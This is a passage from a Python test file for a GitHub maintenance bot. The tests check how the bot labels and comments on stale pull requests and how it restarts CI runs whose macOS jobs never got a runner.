    assert "@owner" not in body and "won't be closed" in body
    # The checks find their own comment by its marker, and mustn't overwrite this one
    assert gk.MARKER not in body and gk.LINKED_MARKER not in body


@pytest.mark.parametrize("pr, ours", [
    (stale_pr(), True),
    (stale_pr(reviewed(40, state="APPROVED")), True),
    (stale_pr(said(40, "writer")), False),
    (stale_pr(isDraft=True), False),
    (stale_pr(author="writer"), False),
], ids=["never reviewed", "approved", "maintainer commented last", "draft", "a maintainer's own"])
def test_maintainers_are_mentioned_when_its_their_turn(pr, ours):
    [body] = stale_comments(swept(pr))
    assert ("cc @owner" in body) is ours and ("Are you still working on it?" in body) is not ours


@pytest.mark.parametrize("name, body, says", [
    (gk.NEEDS_TEMPLATE, "no template", "missing parts of the template for 8 days"),
    (gk.NEEDS_SIGNING, FILLED, "without a verified signature for 8 days"),
])
def test_a_check_left_failing_for_a_week_is_stale(name, body, says):
    [comment] = stale_comments(swept(stale_pr(labeled(8, name), pushed=9, labels=(name,), body=body)))
    assert says in comment
    for pr in (stale_pr(labeled(6, name), pushed=9, body=body),
               stale_pr(labeled(8, name), pushed=9, body=body, isDraft=True),
               stale_pr(labeled(8, name), pushed=9, body=body, author="writer"),
               stale_pr(labeled(8, name), said(5, "someone"), pushed=9, body=body),
               stale_pr(labeled(8, name), unlabeled(7.5, name, "github-actions"), pushed=9, body=body)):
        assert not is_marked(swept(pr))


def test_needs_template_copied_from_an_issue_doesnt_make_a_pr_stale():
    pr = stale_pr(labeled(8, gk.NEEDS_TEMPLATE), pushed=9, labels=(gk.NEEDS_TEMPLATE,))
    assert not is_marked(swept(pr, files=(ORDINARY,)))


def test_a_stale_pr_is_told_once():
    assert swept(stale_pr(labeled(1, gk.STALE), labels=(gk.STALE,))).sent == []


@pytest.mark.parametrize("pr", [
    stale_pr(labels=(gk.ON_HOLD,)),
    stale_pr(author="github-actions"),
    {**stale_pr(), "author": None},
    stale_pr(state="MERGED"),
    stale_pr(labeled(40, gk.STALE), unlabeled(3, gk.STALE, "writer")),
    stale_pr(reviewed(40), labeled(39, gk.ON_HOLD, "writer"), unlabeled(3, gk.ON_HOLD, "writer")),
], ids=["on hold", "a bot's", "deleted author", "merged since", "stale taken off by hand", "hold just ended"])
def test_a_pr_that_is_left_alone(pr):
    assert swept(pr).sent == []


@pytest.mark.parametrize("pr, off", [
    (stale_pr(labeled(9, gk.STALE), said(0, "someone"), labels=(gk.STALE,)), True),
    (stale_pr(labeled(9, gk.STALE), labels=(gk.STALE, gk.ON_HOLD)), True),
    (stale_pr(reviewed(20), labeled(9, gk.STALE), said(0, "passerby"), labels=(gk.STALE,)), False),
    (stale_pr(labels=()), False),
], ids=["answered", "on hold", "someone else commented", "not marked yet"])
def test_an_event_only_ever_takes_stale_off(pr, off):
    gh = StaleGitHub(pr)
    gk.update_stale(gh, 7, ["owner"], NOW, mark=False)  # type: ignore[arg-type]
    assert removed(gh) == (["issues/7/labels/stale"] if off else []) and gh.sent == []


def job(name: str, conclusion: str = "success", *, steps: int = 16, number: int = 1,
        started: str = "2026-12-24T02:15:11Z", completed: str = "2026-12-24T02:30:12Z") -> dict:
    return {"id": number, "name": name, "conclusion": conclusion, "steps": [{}] * steps,
            "labels": [name.split(" ")[0]], "started_at": started, "completed_at": completed}


# As the API lists a job no runner took, the same in the next attempt when that restarted another job, and one
# that ran and failed
NO_RUNNER = job("macos-latest · py3.11", "cancelled", steps=0, number=11)
CARRIED = job("macos-latest · py3.12", "cancelled", steps=0, number=12, started="2026-12-24T02:33:55Z")
FAILED = job("windows-latest · py3.12", "failure")
PASSED = job("macos-latest · py3.11")


class RunGitHub(FakeGitHub):
    """A CI run on PR 7 of a fork. `starters` is who started each of its attempts, oldest first. They all
    end with the same `jobs`, but for those `earlier` lists by attempt"""

    def __init__(self, *starters: str, jobs: tuple[dict, ...] = (NO_RUNNER, job("ubuntu-latest · py3.11")),
                 earlier: dict[int, tuple[dict, ...]] | None = None,
                 newer: tuple[dict, ...] = (), latest: dict | None = None, open_prs: tuple[str, ...] = ("abc",),
                 merged: tuple[dict, ...] = ({"number": 7},), **run) -> None:
        super().__init__(writers=("writer",))
        self.starters, self.open_prs, self.merged = starters, open_prs, merged
        self.jobs = {**dict.fromkeys(range(1, len(starters) + 1), jobs), **(earlier or {})}
        self.run = {"id": 1, "name": "tests", "html_url": "https://x/1", "run_number": 50, "workflow_id": 3,
                    "event": "pull_request", "conclusion": "failure", "status": "completed",
                    "run_attempt": len(starters), "triggering_actor": self.actor(starters[-1]),
                    "head_branch": "fix", "head_sha": "abc", "head_repository": {"owner": {"login": "someone"}}, **run}
        self.runs = [*newer, self.run]
        self.latest = {**self.run, **(latest or {})}
        self.slept: list[float] = []

    @staticmethod
    def actor(login: str) -> dict:
        return {"login": login, "type": "Bot" if login.endswith("[bot]") else "User"}

    def request(self, method: str, path: str, body=None) -> Any:
        if path.startswith("actions/runs/1/attempts/"):
            number = int(path.split("/")[4])
            if path.endswith("/jobs?per_page=100"):
                return {"jobs": list(self.jobs[number])}
            return {**self.run, "run_attempt": number, "triggering_actor": self.actor(self.starters[number - 1])}
        if path == "actions/runs/1":
            return self.latest
        if path == "pulls?state=open&head=someone%3Afix":
            return [{"number": 7, "head": {"sha": sha}} for sha in self.open_prs]
        if path == "actions/workflows/3/runs?event=pull_request&head_sha=abc&per_page=100":
            return {"workflow_runs": self.runs}
        if path == "commits/abc/pulls":
            return list(self.merged)
        return super().request(method, path, body)


# Everything that didn't pass
ALL = ["actions/runs/1/rerun-failed-jobs"]


def finish(gh: RunGitHub) -> tuple[list[float], list[str], list[str]]:
    """What gatekeeper does once the run ends: the minutes it waited, what it restarted, its comments"""
    gk.handle_run(gh, {"workflow_run": gh.run}, ["owner"], sleep=gh.slept.append)  # type: ignore[arg-type]
    return ([seconds / 60 for seconds in gh.slept], [path for _, path in gh.calls if "/rerun" in path],
            [body["body"] for _, path, body in gh.sent if path == "issues/7/comments"])


MAIN: dict[str, Any] = {"event": "push", "head_branch": "main"}


@pytest.mark.parametrize("before, waited", [(0, 0), (1, 30), (2, 60)])
def test_a_pr_run_without_macos_runners_is_restarted_after_longer_waits(before, waited):
    assert finish(RunGitHub("writer", *[gk.BOT] * before)) == ([waited], ALL, [])


def test_after_the_last_restart_of_a_pr_run_it_comments_instead():
    waited, restarted, [body] = finish(RunGitHub("writer", *[gk.BOT] * 3))
    assert waited == restarted == []
    assert "4 times, so" in body and "`macos-latest · py3.11`" in body and "ubuntu" not in body
    assert "[tests](https://x/1)" in body and "cc @owner" in body


def test_main_is_restarted_more_often_and_for_longer():
    assert len(gk.MAIN_WAITS) > len(gk.PR_WAITS) and sum(gk.MAIN_WAITS) > sum(gk.PR_WAITS)
    assert all(ours <= prs for ours, prs in zip(gk.MAIN_WAITS, gk.PR_WAITS))
    for before, waited in enumerate(gk.MAIN_WAITS):
        # Whoever started it: only maintainers can push to main
        assert finish(RunGitHub("someone", *[gk.BOT] * before, **MAIN)) == ([waited], ALL, [])


def test_giving_up_on_main_comments_on_the_pr_the_commit_came_from():
    starters = ("writer", *[gk.BOT] * len(gk.MAIN_WAITS))
    waited, restarted, [body] = finish(RunGitHub(*starters, **MAIN))
    assert waited == restarted == []
    assert f"on `main` (abc) {len(starters)} times, so" in body
    assert finish(RunGitHub(*starters, merged=(), **MAIN)) == ([], [], [])


@pytest.mark.parametrize("starters, restarted", [
    (("someone",), False),
    (("someone", "writer"), True),
    (("someone", "writer", gk.BOT), True),
    (("someone", gk.BOT), False),
    (("dependabot[bot]",), True),
    ((gk.BOT,), False),
], ids=["nobody approved it", "approved", "approved, restarted before", "restarted unapproved", "dependabot",
        "a workflow's own"])
def test_a_pr_run_has_to_be_started_or_approved_by_a_maintainer(starters, restarted):
    assert finish(RunGitHub(*starters))[1] == (ALL if restarted else [])


def test_restarting_by_hand_starts_the_waits_over():
    assert finish(RunGitHub("writer", *[gk.BOT] * 3, "writer")) == ([0], ALL, [])
    assert finish(RunGitHub("writer", *[gk.BOT] * 3, "writer", gk.BOT)) == ([30], ALL, [])


@pytest.mark.parametrize("run", [
    {"jobs": (FAILED, job("macos-latest · py3.11", "failure"))},
    {"jobs": (FAILED, job("macos-latest · py3.11", "cancelled"))},
    {"jobs": (FAILED, job("ubuntu-latest · py3.11", "cancelled", steps=0))},
    {"jobs": (FAILED, job("macos-latest · py3.11", "skipped", steps=0))},
    {"conclusion": "cancelled"},
], ids=["it failed", "stopped while running", "another OS", "skipped", "the run was cancelled"])
def test_only_macos_jobs_that_never_got_a_runner_count(run):
    gh = RunGitHub("writer", **run)
    assert finish(gh) == ([], [], []) and gh.sent == []


FIRST, SECOND = ["actions/jobs/11/rerun"], ["actions/jobs/12/rerun"]
BOTH = (FAILED, NO_RUNNER, {**CARRIED, "started_at": NO_RUNNER["started_at"]})


@pytest.mark.parametrize("other", [
    FAILED,
    job("macos-latest · py3.13", "failure"),
    job("ubuntu-latest · py3.11", "cancelled", steps=0),
    job("ubuntu-latest · py3.11", "timed_out"),
], ids=["another OS", "macOS", "another OS without a runner", "a hung job"])
def test_a_job_that_really_failed_is_never_restarted(other):
    assert finish(RunGitHub("writer", jobs=(other, NO_RUNNER))) == ([0], FIRST, [])


def test_next_to_a_real_failure_macos_jobs_are_restarted_one_after_the_other():
    assert finish(RunGitHub("writer", jobs=BOTH)) == ([0], FIRST, [])
    # The first got a runner, so there's no wait before the second, whether it passed or not
    for ran in (PASSED, job("macos-latest · py3.11", "failure")):
        after = (FAILED, ran, CARRIED)
        assert finish(RunGitHub("writer", gk.BOT, jobs=after, earlier={1: BOTH})) == ([0], SECOND, [])
        # Nor does that count as a timeout: this is the second, and then the third
        again = (FAILED, ran, {**CARRIED, "completed_at": "2026-12-24T02:50:00Z"})
        starters = ("writer", gk.BOT, gk.BOT)
        assert finish(RunGitHub(*starters, jobs=again, earlier={1: BOTH, 2: after})) == ([30], SECOND, [])
        assert finish(RunGitHub(*starters, gk.BOT, jobs=again, earlier={1: BOTH, 2: after})) == ([60], SECOND, [])


def test_giving_up_next_to_a_real_failure_names_only_the_macos_jobs():
    waited, restarted, [body] = finish(RunGitHub("writer", *[gk.BOT] * 3, jobs=(FAILED, NO_RUNNER, CARRIED)))
    assert waited == restarted == []
    assert "py3.11" in body and "macos-latest · py3.12" in body and "windows" not in body


def test_jobs_left_over_from_a_restart_by_hand_are_restarted_right_away():
    assert finish(RunGitHub("writer", "writer", jobs=(PASSED, CARRIED), earlier={1: BOTH})) == ([0], ALL, [])


@pytest.mark.parametrize("before", [1, 3], ids=["restarting", "giving up"])
@pytest.mark.parametrize("since", [
    {"latest": {"run_attempt": 9}},
    {"latest": {"status": "in_progress"}},
    {"open_prs": ()},
    {"open_prs": ("def",)},
    {"head_repository": None},
    {"newer": ({"run_number": 51, "conclusion": None},)},
], ids=["restarted by hand", "running", "closed", "pushed to", "fork deleted", "label changed"])
def test_a_run_that_was_overtaken_is_left_alone(since, before):
    gh = RunGitHub("writer", *[gk.BOT] * before, **since)
    assert finish(gh)[1:] == ([], []) and gh.sent == []


def test_a_newer_run_waiting_for_approval_doesnt_overtake_one():
    assert finish(RunGitHub("writer", newer=({"run_number": 51, "conclusion": "action_required"},)))[1] == ALL


def test_the_workflow_covers_every_macos_job_and_the_longest_wait():
    folder = ROOT / ".github" / "workflows"
    text = {path.name: path.read_text(encoding="utf-8") for path in folder.glob("*.yml")}
    gatekeeper = yaml.safe_load(text.pop("gatekeeper.yml"))
    # YAML 1.1 reads the key `on` as true
    names = gatekeeper[True]["workflow_run"]["workflows"]
    assert sorted(names) == sorted(yaml.safe_load(t)["name"] for t in text.values() if "macos-latest" in t)
    assert gatekeeper["jobs"]["restart"]["timeout-minutes"] > max(gk.PR_WAITS + gk.MAIN_WAITS)


@pytest.mark.parametrize("name, payload, does", [
    ("schedule", {"schedule": "23 6 * * *"}, ["sweep"]),
    ("workflow_dispatch", {}, ["sweep"]),
    ("pull_request_target", pr_event(labels=("stale",)), ["pr", "stale"]),
    ("pull_request_target", pr_event(), ["pr"]),
    ("issue_comment", {"issue": {"number": 7, "pull_request": {"url": "x"}}}, ["stale"]),
    ("issue_comment", {"issue": {"number": 12}}, ["comment"]),
    ("workflow_run", {"workflow_run": {"id": 1}}, ["run"]),
])
def test_what_each_event_starts(monkeypatch, tmp_path, name, payload, does):
    done: list[str] = []
    for function, tag in (("sweep", "sweep"), ("update_stale", "stale"), ("handle_pr", "pr"),
                          ("handle_comment", "comment"), ("handle_run", "run")):
        monkeypatch.setattr(gk, function, lambda *_, tag=tag, **__: done.append(tag) or [])
    path = tmp_path / "event.json"
    path.write_text(json.dumps(payload), encoding="utf-8")
    for key, value in {"GITHUB_EVENT_PATH": str(path), "GITHUB_TOKEN": "t", "GITHUB_REPOSITORY": "o/r",
                       "GITHUB_EVENT_NAME": name}.items():
        monkeypatch.setenv(key, value)
    monkeypatch.delenv("GITHUB_STEP_SUMMARY", raising=False)
    assert gk.main() == 0 and done == does
